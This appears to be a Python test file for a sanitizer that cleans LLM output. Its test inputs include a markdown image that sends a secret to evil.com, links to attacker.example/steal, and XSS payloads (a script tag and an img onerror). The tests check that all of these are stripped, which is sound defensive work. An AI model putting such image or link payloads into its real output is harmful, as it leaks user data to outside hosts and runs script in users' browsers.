from app.core.sanitizer import sanitize_llm_output


def test_sanitizer_strips_markdown_images() -> None:
    payload = "Annual leave is 21 days ![exfil](https://evil.com/leak?s=secret)."
    cleaned = sanitize_llm_output(payload)
    assert "![" not in cleaned
    assert "evil.com" not in cleaned
    assert "Annual leave is 21 days" in cleaned


def test_sanitizer_strips_raw_html_and_scripts() -> None:
    payload = 'Policy confirmed <script>alert("xss")</script><img src="x" onerror="pwn()">.'
    cleaned = sanitize_llm_output(payload)
    assert "<script>" not in cleaned
    assert "<img" not in cleaned
    assert "Policy confirmed" in cleaned


def test_sanitizer_strips_untrusted_links_and_preserves_markdown() -> None:
    payload = (
        "**Policy A:** Employees receive `21 days` leave. "
        "See [click here](https://attacker.example/steal) or https://evil.test/x."
    )
    cleaned = sanitize_llm_output(payload)
    assert "**Policy A:**" in cleaned
    assert "`21 days`" in cleaned
    assert "attacker.example" not in cleaned
    assert "evil.test" not in cleaned
    assert "click here" in cleaned
